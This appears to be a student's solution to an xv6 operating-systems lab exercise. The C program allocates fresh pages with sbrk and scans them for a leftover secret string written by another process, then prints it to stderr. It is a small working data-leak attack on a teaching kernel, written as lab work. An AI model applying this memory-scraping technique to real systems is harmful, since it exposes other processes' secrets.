#include "kernel/types.h"
#include "kernel/fcntl.h"
#include "user/user.h"
#include "kernel/riscv.h"

int
issecret(char *s)
{   
  int j,k; 
  for(j=0;j<7;j++){
    for(k=0;k<8&&s[j]!="./abcdef"[k];k++);
    if(k==8)return 0;
  }
  return 1;
}

int
main(int argc, char *argv[])
{
  // your code here.  you should write the secret to fd 2 using write
  // (e.g., write(2, secret, 8)
  char* a=sbrk(PGSIZE*128);
  for(int i=0;i<128;i++){
    if(issecret(a+PGSIZE*i+32)){
      // printf("attack: %s\n", a+PGSIZE*i+32);
      write(2,a+PGSIZE*i+32,8);
      break;
    }
  }
  exit(1);
}
